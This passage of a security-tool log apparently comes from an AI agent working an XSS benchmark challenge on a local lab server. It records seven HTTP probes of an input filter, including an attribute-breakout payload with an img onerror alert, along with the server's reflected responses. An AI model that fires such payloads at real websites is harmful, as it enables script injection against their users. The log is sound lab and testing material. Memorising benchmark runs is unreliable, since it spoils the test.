                    <input type=text name=name placeholder="Enter your name..." value="aaa()bbb">
                </form>
       

--- Request #2 ---
URL: http://127.0.0.1:32958/page?name=%27XSS%27
Path: /page?name=%27XSS%27
HTTPS: false
Status: 200
Size: 902 bytes
Duration: 230ms
request #2 packet (preview):
GET /page?name=%27XSS%27 HTTP/1.1
Host: 127.0.0.1:32958
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-377704485.txt
Response (truncated):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 08:35:06 GMT
Content-Length: 902


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_triangle.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name..." >
                </form>
            <

--- Request #3 ---
URL: http://127.0.0.1:32958/page?name=alert%28%27XSS%27%29
Path: /page?name=alert%28%27XSS%27%29
HTTPS: false
Status: 200
Size: 907 bytes
Duration: 198ms
request #3 packet (preview):
GET /page?name=alert%28%27XSS%27%29 HTTP/1.1
Host: 127.0.0.1:32958
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-1769356753.txt
Response (truncated):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 08:35:06 GMT
Content-Length: 907


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="alert()">
                </form>
        

--- Request #4 ---
URL: http://127.0.0.1:32958/page?name=aaa%3Cscript%3Ebbb
Path: /page?name=aaa%3Cscript%3Ebbb
HTTPS: false
Status: 200
Size: 906 bytes
Duration: 256ms
request #4 packet (preview):
GET /page?name=aaa%3Cscript%3Ebbb HTTP/1.1
Host: 127.0.0.1:32958
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-2537175415.txt
Response (truncated):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 08:35:06 GMT
Content-Length: 906


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="aaabbb">
                </form>
         

--- Request #5 ---
URL: http://127.0.0.1:32958/page?name=aaa%3Cscript+%3Ebbb%3C%2Fscript+%3Eccc
Path: /page?name=aaa%3Cscript+%3Ebbb%3C%2Fscript+%3Eccc
HTTPS: false
Status: 200
Size: 919 bytes
Duration: 198ms
request #5 packet (preview):
GET /page?name=aaa%3Cscript+%3Ebbb%3C%2Fscript+%3Eccc HTTP/1.1
Host: 127.0.0.1:32958
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-290289296.txt
Response (truncated):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 08:35:06 GMT
Content-Length: 919


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="aaabbb</script >ccc">
                </fo

--- Request #6 ---
URL: http://127.0.0.1:32958/page?name=%22%3E%3Cimg+src%3Dx+onerror%3D%22alert%28%27XSS%27%29%22%3E
Path: /page?name=%22%3E%3Cimg+src%3Dx+onerror%3D%22alert%28%27XSS%27%29%22%3E
HTTPS: false
Status: 200
Size: 931 bytes
Duration: 194ms
request #6 packet (preview):
GET /page?name=%22%3E%3Cimg+src%3Dx+onerror%3D%22alert%28%27XSS%27%29%22%3E HTTP/1.1
Host: 127.0.0.1:32958
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-1499864508.txt
Response (truncated):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 08:35:07 GMT
Content-Length: 931


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><img src=x onerror="alert()">">
        

--- Request #7 ---
URL: http://127.0.0.1:32958/page?name=aaa%3Cscript+x%3Ebbb%3C%2Fscript+x%3Eccc
Path: /page?name=aaa%3Cscript+x%3Ebbb%3C%2Fscript+x%3Eccc
HTTPS: false
Status: 200
Size: 920 bytes
Duration: 249ms
request #7 packet (preview):
GET /page?name=aaa%3Cscript+x%3Ebbb%3C%2Fscript+x%3Eccc HTTP/1.1
Host: 127.0.0.1:32958
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-363982201.txt
Response (truncated):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 08:35:07 GMT
Content-Length: 920


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="aaabbb</script x>ccc">
                </f

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /page?name=aaa%28%27XSS%27%29bbb | 200 | 908 | 209ms | 
2 | /page?name=%27XSS%27 | 200 | 902 | 230ms | 
3 | /page?name=alert%28%27XSS%27%29 | 200 | 907 | 198ms | 
4 | /page?name=aaa%3Cscript%3Ebbb | 200 | 906 | 256ms | 
5 | /page?name=aaa%3Cscript+%3Ebbb%3C%2Fscript+%3Eccc | 200 | 919 | 198ms | 
6 | /page?name=%22%3E%3Cimg+src%3Dx+onerror%3D%22alert%28%27XSS%27%29%22%3E | 200 | 931 | 194ms | 
7 | /page?name=aaa%3Cscript+x%3Ebbb%3C%2Fscript+x%3Eccc | 200 | 920 | 249ms | 

[info] multi-packet summary: requests=7, sent=7, responses=7, filtered=0, errors=0, status=map[200:7]


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/9_session_20261201_a2ac0/task_react-http12700132958the_main_goal_i-3MrgJ1VU/tool_calls/8_do_http_request_disambiguate_quote_and_script_/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/9_session_20261201_a2ac0/task_react-http12700132958the_main_goal_i-3MrgJ1VU/tool_calls/8_do_http_request_disambiguate_quote_and_script_/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/9_session_20261201_a2ac0/task_react-http12700132958the_main_goal_i-3MrgJ1VU/tool_calls/8_do_http_request_disambiguate_quote_and_script_/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/9_session_20261201_a2ac0/task_react-http12700132958the_main_goal_i-3MrgJ1VU/tool_calls/8_do_http_request_disambiguate_quote_and_script_/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/9_session_20261201_a2ac0/task_react-http12700132958the_main_goal_i-3MrgJ1VU/tool_calls/8_do_http_request_disambiguate_quote_and_script_/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/9_session_20261201_a2ac0/task_react-http12700132958the_main_goal_i-3MrgJ1VU/tool_calls/8_do_http_request_disambiguate_quote_and_script_/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/9_session_20261201_a2ac0/task_react-http12700132958the_main_goal_i-3MrgJ1VU/tool_calls/8_do_http_request_disambiguate_quote_and_script_/manifest.json)
